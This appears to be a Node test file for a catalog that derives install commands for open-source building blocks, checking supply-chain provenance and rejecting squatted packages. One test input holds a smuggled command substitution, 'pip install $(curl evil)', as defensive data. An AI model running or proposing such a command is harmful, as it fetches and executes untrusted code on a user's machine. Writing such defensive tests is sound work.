import test from 'node:test';
import assert from 'node:assert/strict';
import { candidates, describe, published, reusable, reuseOf } from '../scripts/bausteine.mjs';
import { blockRow, blocksFor, groupBlocks, licenceHint, useSection } from '../scripts/bausteinseiten.mjs';
import { assemble } from '../scripts/build.mjs';
import { createSearch, buildIndex } from '../mcp/search.mjs';
import { searchCatalog } from '../mcp/worker.mjs';

const NOW = Date.parse('2026-12-23T00:00:00Z');
const fresh = { license: 'MIT', language: 'Python', pushed: '2026-12-01T00:00:00Z' };
const entry = (id, more = {}) => ({ id, name: id, type: 'project', summary: `Was ${id} macht.`, tags: [], provider: { name: 'x', level: 'community' }, urls: { home: `https://github.com/me/${id}`, repo: `https://github.com/me/${id}` }, access: { auth: 'none' }, ...more });

test('package names come from the manifests first, private packages are left out', () => {
  const found = candidates({ 'pyproject.toml': '[build-system]\nrequires = []\n[project]\nname = "zamg"\n', 'package.json': '{"name":"intern","private":true}' }, 'pip install -U andere\nnpx -y @me/server; pip install $(curl evil)');
  assert.deepEqual(found, [{ registry: 'pypi', name: 'zamg' }, { registry: 'pypi', name: 'andere' }, { registry: 'npm', name: '@me/server' }]);
});

const pypi = (name, repository, link = 'https://github.com/me/zamg') => ({
  [`https://pypi.org/pypi/${name}/json`]: { info: { version: '0.8.0', project_urls: { Repository: link } }, urls: [{ filename: 'x.whl' }] },
  ...(repository ? { [`https://pypi.org/integrity/${name}/0.8.0/x.whl/provenance`]: { attestation_bundles: [{ publisher: { kind: 'GitHub', repository } }] } } : {}),
});
const npm = (name, repository) => ({
  [`https://registry.npmjs.org/${name}/latest`]: { version: '1.0.0', bin: { x: 'x.js' }, repository: { url: 'git+https://github.com/me/ris.git' }, dist: repository ? { attestations: {} } : {} },
  [`https://registry.npmjs.org/-/npm/v1/attestations/${name}@1.0.0`]: { attestations: [{ predicateType: 'https://slsa.dev/provenance/v1', bundle: { dsseEnvelope: { payload: Buffer.from(JSON.stringify({ predicate: { buildDefinition: { externalParameters: { workflow: { repository } } } } })).toString('base64') } } }] },
});
const from = (answers) => async (url) => answers[url] ?? null;

test('a package needs proof that this repository built it, a link back is not enough', async () => {
  const ask = (repo, registry, name, answers) => published(repo, [{ registry, name }], from(answers));
  assert.equal((await ask('me/zamg', 'pypi', 'zamg', pypi('zamg', 'Me/Zamg'))).command, 'pip install zamg');
  // Somebody registers a free name and claims our repository: linked, but not built there.
  assert.equal(await ask('me/zamg', 'pypi', 'zamg', pypi('zamg', null)), null);
  assert.equal(await ask('me/zamg', 'pypi', 'zamg', pypi('zamg', 'boese/zamg')), null);
  assert.equal((await ask('me/ris', 'npm', 'ris', npm('ris', 'https://github.com/me/ris'))).command, 'npx ris');
  assert.equal(await ask('me/ris', 'npm', 'ris', npm('ris', null)), null);
  assert.equal(await ask('me/ris', 'npm', 'ris', npm('ris', 'https://github.com/boese/ris')), null);
  // Built before the repository moved to its new owner.
  const moved = { ...npm('ris', 'https://github.com/alt/ris'), 'https://api.github.com/repos/alt/ris': { full_name: 'me/ris' } };
  assert.equal((await ask('me/ris', 'npm', 'ris', moved)).command, 'npx ris');
  assert.equal(await published('me/ris', [{ registry: 'npm', name: 'ris' }], async () => { throw new Error('offline'); }), null);
});

test('without a package the repository decides how it is used', () => {
  assert.match(describe('me/ha', ['hacs.json', 'custom_components'], {}, null).page, /owner=me&repository=ha&category=integration$/);
  assert.equal(describe('me/ha', ['hacs.json'], {}, null).command, undefined);
  assert.equal(describe('me/go', ['go.mod', 'main.go'], { 'go.mod': 'module github.com/me/go\n' }, null).command, 'go install github.com/me/go@latest');
  assert.equal(describe('me/go', ['go.mod'], { 'go.mod': 'module github.com/fremd/go\n' }, null).command, 'git clone https://github.com/me/go.git');
  assert.equal(describe('me/py', ['pyproject.toml'], { 'pyproject.toml': '[build-system]\n' }, null).command, 'pip install git+https://github.com/me/py');
  // Only a list of what the program needs, nothing to install.
  assert.equal(describe('me/py', ['pyproject.toml'], { 'pyproject.toml': '[project]\nname = "app"\n' }, null).kind, 'source');
});

test('a building block is open, licensed, active and a project', () => {
  assert.ok(reusable(entry('a'), fresh, NOW));
  for (const bad of [{ ...fresh, license: 'NOASSERTION' }, { ...fresh, license: null }, { ...fresh, license: 'CC-BY-NC-4.0' }, { ...fresh, archived: true }, { ...fresh, pushed: '2025-12-01T00:00:00Z' }, null]) assert.equal(reusable(entry('a'), bad, NOW), false);
  assert.equal(reusable(entry('a', { type: 'api' }), fresh, NOW), false);
  assert.equal(reusable(entry('a', { urls: { home: 'https://example.at' } }), fresh, NOW), false);
  // Findings about another repository are not carried over.
  assert.equal(reuseOf(entry('a'), fresh, { repo: 'me/b', kind: 'source' }, NOW), null);
  assert.deepEqual(reuseOf(entry('a'), fresh, { repo: 'me/a', checked: '2026-12-23', kind: 'source', command: 'x' }, NOW), { repo: 'me/a', kind: 'source', command: 'x', license: 'MIT', language: 'Python', pushed: fresh.pushed });
});

const pushed = new Date().toISOString();
const quelle = entry('quelle', { name: 'Quelle', type: 'api', summary: 'Abfahrten in Echtzeit.' });
const items = assemble([
  quelle,
  entry('tool', { name: 'Tool <b>', builds_on: ['quelle'], summary: 'Liest Abfahrten.' }),
  entry('app', { builds_on: ['quelle'], summary: 'Zeigt Abfahrten.' }),
], {}, { tool: { ...fresh, pushed } }, { tool: { repo: 'me/tool', checked: '2026-12-23', kind: 'package', command: 'pip install tool', registry: 'PyPI', page: 'https://pypi.org/project/tool/', version: '1.0' } });
const byId = new Map(items.map((e) => [e.id, e]));
const esc = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/"/g, '&quot;');
const h = { esc, dateDe: () => '1.12.2026', codeBox: (label, text) => `<pre data-label="${label}">${esc(text)}</pre>` };

test('sources show the building blocks made for them, applications stay out', () => {
  const html = blocksFor(byId.get('quelle'), byId, h);
  assert.match(html, /Ein Baustein dafür/);
  assert.match(html, /pip install tool/);
  assert.match(html, /Tool &lt;b>/);
  assert.doesNotMatch(html, /Zeigt Abfahrten/);
  assert.doesNotMatch(html, /Nutzt/, 'the page itself is not repeated');
  assert.match(blockRow(byId.get('tool'), byId, '../', h), /Nutzt <a href="..\/e\/quelle\/">/);
  assert.equal(blocksFor(byId.get('app'), byId, h), '');
  assert.equal(useSection(byId.get('app'), h), '');
  assert.match(useSection(byId.get('tool'), h), /Laut PyPI aus genau diesem Repository gebaut/);
});

test('every building block stands in exactly one group', () => {
  const groups = groupBlocks([...items, { ...byId.get('tool'), id: 'm', tags: ['mcp'] }]);
  assert.deepEqual(groups.map((g) => [g.id, g.list.map((e) => e.id)]), [['mcp', ['m']], ['pakete', ['tool']]]);
});

test('licence hints tell copyleft from permissive licences', () => {
  assert.match(licenceHint('MIT'), /geschlossenen/);
  assert.match(licenceHint('MIT-0'), /ohne Auflagen/);
  assert.match(licenceHint('AGPL-3.0'), /Dienst im Netz/);
  assert.match(licenceHint('GPL-3.0'), /^Wer ein Programm/);
  assert.equal(licenceHint('OSL-3.0'), '');
});

test('the search finds building blocks and names the install command', () => {
  const index = buildIndex(items, [], []);
  assert.ok(createSearch(index));
  const { results } = searchCatalog(index, [], { query: 'Abfahrten', type: 'building-block' });
  assert.deepEqual(results.map((r) => r.id), ['tool']);
  assert.equal(results[0].reuse.command, 'pip install tool');
  assert.deepEqual(searchCatalog(index, [], { query: 'Abfahrten', type: 'project' }).results.map((r) => r.id).sort(), ['app', 'tool']);
});
